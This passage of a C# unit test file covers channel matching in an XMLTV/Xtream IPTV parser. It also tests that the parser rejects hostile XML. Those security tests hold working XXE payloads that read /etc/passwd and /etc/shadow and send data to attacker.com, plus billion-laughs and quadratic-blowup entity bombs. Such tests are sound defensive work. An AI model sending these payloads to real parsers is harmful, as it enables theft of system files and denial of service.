            new() { ProviderIndex = 1, StreamId = 200, Name = "DAZN 1" },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Equal(2, source.ChannelMappings.Count);
        Assert.True(source.ChannelMappings[0].IsManual);
        Assert.Equal(999, source.ChannelMappings[0].StreamId);
        Assert.Equal("dazn", source.ChannelMappings[1].ExternalChannelId);
        Assert.Equal("provider-1", source.ChannelMappings[1].ProviderId);
        Assert.Equal(200, source.ChannelMappings[1].StreamId);
        var candidates = Assert.Single(source.AmbiguousMappings).Candidates;
        Assert.Collection(
            candidates,
            c =>
            {
                Assert.Equal("provider-1", c.ProviderId);
                Assert.Equal(100, c.StreamId);
            },
            c =>
            {
                Assert.Equal("provider-0", c.ProviderId);
                Assert.Equal(100, c.StreamId);
            });
        Assert.Empty(source.UnmappedChannelIds);
    }

    [Theory]
    [InlineData("dummy-123")]
    [InlineData("DUMMY-123")]
    public void MatchChannels_DummyId_IsNotAutomaticallyMapped(string id)
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel> { new() { ChannelId = id, DisplayNames = new List<string> { "DAZN 1" } } };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "DAZN 1" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Empty(source.AmbiguousMappings);
        Assert.Equal(id, Assert.Single(source.UnmappedChannelIds));
    }

    [Fact]
    public void MatchChannels_DummyId_PreservesManualMapping()
    {
        var source = new ExternalXmltvSource();
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "dummy-123",
            ProviderId = "provider-1",
            StreamId = 100,
            IsManual = true,
        });
        var xmltvChannels = new List<XmltvChannel> { new() { ChannelId = "dummy-123", DisplayNames = new List<string> { "DAZN 1" } } };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "DAZN 1" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        var mapping = Assert.Single(source.ChannelMappings);
        Assert.True(mapping.IsManual);
        Assert.Equal("provider-1", mapping.ProviderId);
        Assert.Empty(source.UnmappedChannelIds);
    }

    [Theory]
    [InlineData(-1)]
    [InlineData(3)]
    public void MatchChannels_InvalidProviderIndex_ThrowsInsteadOfCreatingUnqualifiedMapping(int providerIndex)
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel> { new() { ChannelId = "ch1", DisplayNames = new List<string> { "DAZN 1" } } };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = providerIndex, StreamId = 100, Name = "DAZN 1" } };

        Assert.Throws<ArgumentException>(() => _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs()));
        Assert.Empty(source.ChannelMappings);
    }

    [Fact]
    public void MatchChannels_MissingProviderId_ThrowsInsteadOfCreatingUnqualifiedMapping()
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel> { new() { ChannelId = "ch1", DisplayNames = new List<string> { "DAZN 1" } } };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "DAZN 1" } };
        var providers = CreateProviderConfigs();
        providers[0].ProviderId = string.Empty;

        Assert.Throws<ArgumentException>(() => _parser.MatchChannels(xmltvChannels, xtreamChannels, source, providers));
        Assert.Empty(source.ChannelMappings);
    }

    [Fact]
    public void MatchChannels_WithMultipleCandidates_FlagsAsAmbiguous()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Sky Sports" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sky Sports",
                CategoryId = 1,
                IsAdult = false,
            },
            new()
            {
                ProviderIndex = 1,
                StreamId = 200,
                Name = "Sky Sports",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Single(source.AmbiguousMappings);
        Assert.Equal("ch1", source.AmbiguousMappings[0].ExternalChannelId);
        Assert.Equal(2, source.AmbiguousMappings[0].Candidates.Count);
    }

    [Fact]
    public void MatchChannels_WithNoMatch_FlagsAsUnmapped()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Unknown Channel XYZ" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sky Sports",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Empty(source.AmbiguousMappings);
        Assert.Single(source.UnmappedChannelIds);
        Assert.Equal("ch1", source.UnmappedChannelIds[0]);
    }

    [Fact]
    public void MatchChannels_SkipsAlreadyMappedChannels()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "ch1",
            ProviderId = "provider-0",
            StreamId = 100,
        });

        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Sky Sports" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sky Sports",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Single(source.ChannelMappings);
    }

    [Fact]
    public void MatchChannels_ClearsAmbiguousAndUnmappedOnEachRun()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        source.AmbiguousMappings.Add(new ExternalAmbiguousMapping
        {
            ExternalChannelId = "old-ambiguous",
            Candidates = new List<ExternalChannelMapping>(),
        });
        source.UnmappedChannelIds.Add("old-unmapped");

        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Sky Sports" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sky Sports",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.AmbiguousMappings);
        Assert.Empty(source.UnmappedChannelIds);
        Assert.Single(source.ChannelMappings);
    }

    // R-17: XXE Prevention Tests
    [Fact]
    public void ParseXmltvChannels_XxeExternalEntity_Blocked_ReturnsEmpty()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        const string xxePayload = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<!DOCTYPE tv [
  <!ENTITY xxe SYSTEM ""file:///etc/passwd"">
]>
<tv>
  <channel id=""channel1"">
    <display-name>&xxe;</display-name>
  </channel>
</tv>";

        var result = _parser.ParseXmltvChannels(xxePayload, source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
    }

    [Fact]
    public void ParseXmltvChannels_XxeParameterEntity_Blocked_ReturnsEmpty()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        const string xxePayload = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<!DOCTYPE tv [
  <!ENTITY % file SYSTEM ""file:///etc/shadow"">
  <!ENTITY % eval ""<!ENTITY &#x25; exfiltrate SYSTEM 'http://attacker.com/?%file;'>"">
  %eval;
  %exfiltrate;
]>
<tv>
  <channel id=""channel1"">
    <display-name>Test</display-name>
  </channel>
</tv>";

        var result = _parser.ParseXmltvChannels(xxePayload, source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
    }

    [Fact]
    public void ParseXmltvChannels_XxeHttpEntity_Blocked_ReturnsEmpty()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        const string xxePayload = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<!DOCTYPE tv [
  <!ENTITY xxe SYSTEM ""http://attacker.com/malicious.xml"">
]>
<tv>
  <channel id=""channel1"">
    <display-name>&xxe;</display-name>
  </channel>
</tv>";

        var result = _parser.ParseXmltvChannels(xxePayload, source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
    }

    // R-18: Entity Expansion Limits Tests
    [Fact]
    public void ParseXmltvChannels_BillionLaughsAttack_Blocked_ReturnsEmpty()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        const string billionLaughs = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<!DOCTYPE tv [
  <!ENTITY lol ""lol"">
  <!ENTITY lol2 ""&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"">
  <!ENTITY lol3 ""&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;"">
  <!ENTITY lol4 ""&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;"">
  <!ENTITY lol5 ""&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;"">
]>
<tv>
  <channel id=""channel1"">
    <display-name>&lol5;</display-name>
  </channel>
</tv>";

        var result = _parser.ParseXmltvChannels(billionLaughs, source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
    }

    [Fact]
    public void ParseXmltvChannels_QuadraticBlowup_Blocked_ReturnsEmpty()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        const string quadraticBlowup = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<!DOCTYPE tv [
  <!ENTITY bomb ""xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"">
]>
<tv>
  <channel id=""channel1"">
    <display-name>&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;&bomb;</display-name>
  </channel>
</tv>";

        var result = _parser.ParseXmltvChannels(quadraticBlowup, source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
    }

    [Fact]
    public void ParseXmltvChannels_MaxCharactersInDocument_Enforced()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var largeContent = new System.Text.StringBuilder();
        largeContent.Append(@"<?xml version=""1.0"" encoding=""UTF-8""?><tv>");

        const long targetSize = 101 * 1024 * 1024;
        long currentSize = largeContent.Length;
        while (currentSize < targetSize)
        {
            largeContent.Append("<channel id=\"ch1\"><display-name>");
            long remainingSize = targetSize - currentSize - 100;
            if (remainingSize > 0)
            {
                int chunkSize = (int)System.Math.Min(1024, remainingSize);
                for (int i = 0; i < chunkSize; i++)
                {
                    largeContent.Append('x');
                }
            }
            largeContent.Append("</display-name></channel>");
            currentSize = largeContent.Length;
        }

        largeContent.Append("</tv>");

        var result = _parser.ParseXmltvChannels(largeContent.ToString(), source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
    }

    [Fact]
    public void ParseXmltvChannels_LargeEntityExpansion_Blocked()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        const string largeExpansion = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<!DOCTYPE tv [
  <!ENTITY huge ""This is a large entity with repeated content. This is a large entity with repeated content. This is a large entity with repeated content. This is a large entity with repeated content. This is a large entity with repeated content."">
  <!ENTITY huge2 ""&huge;&huge;&huge;&huge;&huge;&huge;&huge;&huge;&huge;&huge;"">
  <!ENTITY huge3 ""&huge2;&huge2;&huge2;&huge2;&huge2;&huge2;&huge2;&huge2;&huge2;&huge2;"">
]>
<tv>
  <channel id=""channel1"">
    <display-name>&huge3;</display-name>
  </channel>
</tv>";

        var result = _parser.ParseXmltvChannels(largeExpansion, source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
    }

    // R-19: DTD Attack Handling Tests
    [Fact]
    public void ParseXmltvChannels_DoctypeDeclaration_Blocked_ReturnsEmpty()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        const string dtdPayload = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<!DOCTYPE tv [
  <!ELEMENT tv (channel)*>
  <!ELEMENT channel (display-name, icon?)>
  <!ELEMENT display-name (#PCDATA)>
  <!ELEMENT icon EMPTY>
]>
<tv>
  <channel id=""channel1"">
    <display-name>Test Channel</display-name>
  </channel>
</tv>";

        var result = _parser.ParseXmltvChannels(dtdPayload, source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
        Assert.Contains("DTD", source.LastParseError, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void ParseXmltvChannels_DoctypeWithExternalSubset_Blocked()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        const string dtdExternal = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<!DOCTYPE tv PUBLIC ""-//TVGUIDE//DTD XMLTV//EN"" ""http://xmltv.cvs.sourceforge.net/viewvc/*checkout*/xmltv/xmltv.dtd"">
<tv>
  <channel id=""channel1"">
    <display-name>Test Channel</display-name>
  </channel>
</tv>";

        var result = _parser.ParseXmltvChannels(dtdExternal, source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
    }

    [Fact]
    public void ParseXmltvChannels_DoctypeWithSystemId_Blocked()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        const string dtdSystem = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<!DOCTYPE tv SYSTEM ""http://attacker.com/malicious.dtd"">
<tv>
  <channel id=""channel1"">
    <display-name>Test Channel</display-name>
  </channel>
</tv>";

        var result = _parser.ParseXmltvChannels(dtdSystem, source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
    }

    [Fact]
    public void ParseXmltvChannels_ValidXmlWithoutDtd_Succeeds()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        const string validXml = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<tv>
  <channel id=""channel1"">
    <display-name lang=""en"">Sky Sports</display-name>
    <icon src=""http://example.com/sky.png"" />
  </channel>
  <channel id=""channel2"">
    <display-name lang=""en"">BBC One</display-name>
  </channel>
  <programme start=""20261213101606 +0100"" stop=""20261213111606 +0100"" channel=""channel1"">
    <title>Test Programme</title>
  </programme>
</tv>";

        var result = _parser.ParseXmltvChannels(validXml, source);

        Assert.NotEmpty(result);
        Assert.Equal(2, result.Count);
        Assert.Equal("channel1", result[0].ChannelId);
        Assert.Contains("Sky Sports", result[0].DisplayNames);
        Assert.Equal("http://example.com/sky.png", result[0].IconUrl);
        Assert.Equal("channel2", result[1].ChannelId);
        Assert.Null(source.LastParseError);
    }

    [Fact]
    public void ParseXmltvChannels_RootElementNotTv_ReturnsEmpty()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        const string wrongRoot = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<invalid>
  <channel id=""channel1"">
    <display-name>Test</display-name>
  </channel>
</invalid>";

        var result = _parser.ParseXmltvChannels(wrongRoot, source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
        Assert.Contains("Root element is not <tv>", source.LastParseError);
    }

    [Fact]
    public void ParseXmltvChannels_MalformedXml_ReturnsEmpty()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        const string malformed = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<tv>
  <channel id=""channel1"">
    <display-name>Test
  </channel>
</tv>";

        var result = _parser.ParseXmltvChannels(malformed, source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
    }

    // R-20 through R-26: Confidence Scoring Regression Tests
    [Fact]
    public void TestManualMappingAlwaysPriority()
    {
        // Setup: Create existing ChannelMapping with IsManual=true
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "ch1",
            ProviderId = "provider-0",
            StreamId = 100,
            IsManual = true,
            Confidence = 100,
            MatchMethod = "ManualMapping",
        });

        // Setup: Other Xtream channels that might match
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Sky Sports" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sky Sports",
                CategoryId = 1,
                IsAdult = false,
            },
            new()
            {
                ProviderIndex = 1,
                StreamId = 200,
                Name = "Sky Sports",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        // Action: Call MatchChannels() - should skip ch1 as it's already mapped
        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        // Verify: Manual mapping is preserved
        Assert.Single(source.ChannelMappings);
        Assert.Equal("ch1", source.ChannelMappings[0].ExternalChannelId);
        Assert.Equal(100, source.ChannelMappings[0].StreamId);
        Assert.True(source.ChannelMappings[0].IsManual);
        Assert.Equal(100, source.ChannelMappings[0].Confidence);
        Assert.Equal("ManualMapping", source.ChannelMappings[0].MatchMethod);
    }

    [Fact]
    public void TestPersistedMappingRevalidated()
    {
        // Setup: Create existing ChannelMapping with Confidence=50 (conservative from earlier run)
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var oldTimestamp = DateTime.UtcNow.AddDays(-1);
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "ch1",
            ProviderId = "provider-0",
            StreamId = 100,
            IsManual = false,
            Confidence = 50,
            MatchMethod = "ConservativeMatch",
            LastVerifiedUtc = oldTimestamp,
        });

        // Setup: Provider still exists in ProviderConfigs
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Sports Network" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sports Network",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Single(source.ChannelMappings);
        Assert.Equal(50, source.ChannelMappings[0].Confidence);
        Assert.Equal("ConservativeMatch", source.ChannelMappings[0].MatchMethod);
        Assert.True(source.ChannelMappings[0].LastVerifiedUtc > oldTimestamp);
    }

    [Fact]
    public void TestPersistedMappingStaleProvider()
    {
        // Setup: Create existing ChannelMapping pointing to now-deleted provider
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "ch1",
            ProviderId = "provider-99", // No longer in active providers
            StreamId = 100,
            IsManual = false,
            Confidence = 50,
            MatchMethod = "ConservativeMatch",
        });

        // Setup: XMLTV channel matches a different available provider's channel
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "News Network" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 1,
                StreamId = 200,
                Name = "News Network",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Single(source.ChannelMappings);
        Assert.Equal("provider-1", source.ChannelMappings[0].ProviderId);
        Assert.Equal(200, source.ChannelMappings[0].StreamId);
    }

    [Fact]
    public void TestConservativeMatchScoring()
    {
        // Setup: XMLTV channel with fuzzy name match
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Sports HD Network" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sports Network",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        // Action: Call MatchChannels()
        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        // Verify: Mapping is created with Confidence=50
        Assert.Single(source.ChannelMappings);
        var mapping = source.ChannelMappings[0];
        Assert.Equal(50, mapping.Confidence);
        Assert.Equal("ConservativeMatch", mapping.MatchMethod);
    }

    [Fact]
    public void TestConfidenceGapValid_HighConfidence()
    {
        // Setup: XMLTV channel with exact name match
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Premium Channel" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Premium Channel",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        // Action: Call MatchChannels()
        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        // Verify: Confidence >= 50 produces mapping
        Assert.Single(source.ChannelMappings);
        Assert.True(source.ChannelMappings[0].Confidence >= 50);
        Assert.Empty(source.AmbiguousMappings);
    }

    [Fact]
    public void TestAmbiguousMultipleCandidates_SameProvider()
    {
        // Setup: XMLTV channel with name matching multiple Xtream channels from SAME provider
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Sports" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sports",
                CategoryId = 1,
                IsAdult = false,
            },
            new()
            {
                ProviderIndex = 0,
                StreamId = 101,
                Name = "Sports",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        // Action: Call MatchChannels()
        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        // Verify: Added to AmbiguousMappings (not ChannelMappings) due to multiple candidates
        Assert.Empty(source.ChannelMappings);
        Assert.Single(source.AmbiguousMappings);
        Assert.Equal("ch1", source.AmbiguousMappings[0].ExternalChannelId);
        Assert.Equal(2, source.AmbiguousMappings[0].Candidates.Count);
    }

    [Fact]
    public void TestAmbiguousMultipleCandidates_DifferentProviders()
    {
        // Setup: XMLTV channel with name matching identical channels from different providers
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Sky Sports" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sky Sports",
                CategoryId = 1,
                IsAdult = false,
            },
            new()
            {
                ProviderIndex = 1,
                StreamId = 200,
                Name = "Sky Sports",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        // Action: Call MatchChannels()
        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        // Verify: Added to AmbiguousMappings with both candidates
        Assert.Empty(source.ChannelMappings);
        Assert.Single(source.AmbiguousMappings);
        var ambiguousMapping = source.AmbiguousMappings[0];
        Assert.Equal("ch1", ambiguousMapping.ExternalChannelId);
        Assert.Equal(2, ambiguousMapping.Candidates.Count);
        Assert.Contains(ambiguousMapping.Candidates, c => c.ProviderId == "provider-0" && c.StreamId == 100);
        Assert.Contains(ambiguousMapping.Candidates, c => c.ProviderId == "provider-1" && c.StreamId == 200);
    }

    [Fact]
    public void TestRevalidatedAutomaticUsesCurrentConfidence()
    {
        // Setup: Create existing ChannelMapping with Confidence=75
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "ch1",
            ProviderId = "provider-0",
            StreamId = 100,
            IsManual = false,
            Confidence = 75,
            MatchMethod = "PersistedAutomatic75",
        });

        // Setup: Provider still exists
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Premium Service" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Premium Service",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        // Action: Call MatchChannels()
        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Single(source.ChannelMappings);
        Assert.Equal(50, source.ChannelMappings[0].Confidence);
        Assert.Equal("ConservativeMatch", source.ChannelMappings[0].MatchMethod);
    }

    [Fact]
    public void TestNoMatchRejected()
    {
        // Setup: XMLTV channel with unique name (no Xtream channel matches)
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "UniqueXYZ123" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sky Sports",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        // Action: Call MatchChannels()
        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        // Verify: Added to UnmappedChannelIds (not ChannelMappings)
        Assert.Empty(source.ChannelMappings);
        Assert.Single(source.UnmappedChannelIds);
        Assert.Equal("ch1", source.UnmappedChannelIds[0]);
    }

    [Fact]
    public void TestManualOverridePersistedIgnored()
    {
        // Setup: Create old mapping with Confidence=50, IsManual=false
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "ch1",
            ProviderId = "provider-0",
            StreamId = 100,
            IsManual = false,
            Confidence = 50,
            MatchMethod = "ConservativeMatch",
        });

        // Setup: Try to match the same channel again
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Test Channel" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Test Channel",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Single(source.ChannelMappings);
        Assert.False(source.ChannelMappings[0].IsManual);
        Assert.Equal(50, source.ChannelMappings[0].Confidence);
    }

    [Fact]
    public void TestMatchMethodDynamicUpdate()
    {
        // Setup: Run initial MatchChannels() with Confidence=50 matches
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Channel One" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Channel One",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());
        var firstMatchMethod = source.ChannelMappings[0].MatchMethod;
        Assert.NotEmpty(firstMatchMethod);

        // Setup: Clear mappings for second run
        source.ChannelMappings.Clear();
        source.AmbiguousMappings.Clear();
        source.UnmappedChannelIds.Clear();

        // Add back the mapping (simulating persistence)
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "ch1",
            ProviderId = "provider-0",
            StreamId = 100,
            IsManual = false,
            Confidence = 50,
            MatchMethod = "ConservativeMatch",
        });

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        // Verify: Mapping is still single (not duplicated)
        Assert.Single(source.ChannelMappings);
    }

    [Fact]
    public void TestLastVerifiedUtcTimestamp()
    {
        // Setup: Create existing ChannelMapping with old LastVerifiedUtc timestamp
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var oldTimestamp = DateTime.UtcNow.AddDays(-7);
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "ch1",
            ProviderId = "provider-0",
            StreamId = 100,
            IsManual = false,
            Confidence = 50,
            MatchMethod = "ConservativeMatch",
            LastVerifiedUtc = oldTimestamp,
        });

        // Setup: Provider still exists and the channel name still matches.
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Service Channel" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Service Channel",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        var beforeCall = DateTime.UtcNow;

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        var afterCall = DateTime.UtcNow;

        Assert.Single(source.ChannelMappings);
        var timestamp = source.ChannelMappings[0].LastVerifiedUtc;
        Assert.InRange(timestamp, beforeCall, afterCall);
    }
}
